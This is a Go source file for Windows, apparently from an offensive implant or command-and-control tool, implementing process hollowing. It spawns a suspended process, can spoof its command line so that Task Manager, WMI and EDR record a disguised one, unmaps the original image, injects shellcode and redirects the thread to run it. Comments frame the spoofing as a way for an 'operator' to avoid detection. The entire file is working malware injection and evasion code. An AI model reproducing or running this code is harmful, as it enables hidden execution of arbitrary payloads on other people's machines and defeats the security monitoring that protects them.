//go:build windows

package main

import (
	"fmt"
	"syscall"
	"unsafe"
)

var (
	procReadProcessMemory = k32.NewProc("ReadProcessMemory")
)

func hollowProcess(targetPath string, shellcode []byte) error {
	exePtr, _ := syscall.UTF16PtrFromString(targetPath)
	var si startupInfoExW
	si.cb = uint32(unsafe.Sizeof(si))
	si.dwFlags = 0x00000001
	var pi processInformation

	ret, _, _ := procCreateProcessW.Call(
		uintptr(unsafe.Pointer(exePtr)), 0, 0, 0, 0,
		uintptr(createSuspended), 0, 0,
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	if ret == 0 {
		return fmt.Errorf("CreateProcessW failed for %s", targetPath)
	}
	hProc := pi.hProcess
	hThread := pi.hThread
	defer procCloseHandle.Call(hProc)
	defer procCloseHandle.Call(hThread)

	// argue: apply while the child is still suspended. A disguised command line
	// is what Task Manager/WMI/EDR record for this process; the real image still
	// executes because CreateProcess already parsed the genuine arguments.
	//
	// A failure terminates the child and fails the task instead of continuing:
	// an operator who set argue is relying on the disguise, and an undisguised
	// child is the exact detection event they were avoiding. Reporting success
	// here would be the "says it worked, nothing happened" shape.
	if disguise := currentArgue(); disguise != "" {
		if err := argueChildCommandLine(hProc, disguise); err != nil {
			procTerminateProcess.Call(hProc, 1)
			return fmt.Errorf("argue failed on %s, child terminated: %w", targetPath, err)
		}
	}

	ntdll := syscall.NewLazyDLL("ntdll.dll")
	procNtQueryInformationProcess := ntdll.NewProc("NtQueryInformationProcess")

	var pbi [48]byte
	r1, _, _ := procNtQueryInformationProcess.Call(
		hProc, 0, uintptr(unsafe.Pointer(&pbi[0])),
		uintptr(len(pbi)), 0,
	)
	if r1 != 0 {
		procTerminateProcess.Call(hProc, 1)
		return fmt.Errorf("NtQueryInformationProcess failed")
	}
	pebAddr := *(*uintptr)(unsafe.Pointer(&pbi[16]))

	var pebBuf [24]byte
	var read uint32
	r2, _, _ := procReadProcessMemory.Call(
		hProc, pebAddr, uintptr(unsafe.Pointer(&pebBuf[0])),
		uintptr(len(pebBuf)), uintptr(unsafe.Pointer(&read)),
	)
	if r2 == 0 {
		procTerminateProcess.Call(hProc, 1)
		return fmt.Errorf("ReadProcessMemory PEB failed")
	}
	imageBase := *(*uintptr)(unsafe.Pointer(&pebBuf[16]))

	procNtUnmapViewOfSection := ntdll.NewProc("NtUnmapViewOfSection")
	r3, _, _ := procNtUnmapViewOfSection.Call(hProc, imageBase)
	if r3 != 0 {
		procTerminateProcess.Call(hProc, 1)
		return fmt.Errorf("NtUnmapViewOfSection failed: 0x%X", r3)
	}

	addr, err := allocateRX(hProc, shellcode)
	if err != nil {
		procTerminateProcess.Call(hProc, 1)
		return fmt.Errorf("allocateRX failed: %w", err)
	}

	var ctx threadContext
	ctx.contextFlags = contextFull
	r4, _, _ := procGetThreadContext.Call(hThread, uintptr(unsafe.Pointer(&ctx)))
	if r4 == 0 {
		procTerminateProcess.Call(hProc, 1)
		return fmt.Errorf("GetThreadContext failed")
	}

	ctx.rip = uint64(addr)
	r5, _, _ := procSetThreadContext.Call(hThread, uintptr(unsafe.Pointer(&ctx)))
	if r5 == 0 {
		procTerminateProcess.Call(hProc, 1)
		return fmt.Errorf("SetThreadContext failed; hollowed process terminated")
	}
	resumed, _, _ := procResumeThread.Call(hThread)
	if resumed == ^uintptr(0) {
		procTerminateProcess.Call(hProc, 1)
		return fmt.Errorf("ResumeThread failed; hollowed process terminated")
	}

	return nil
}
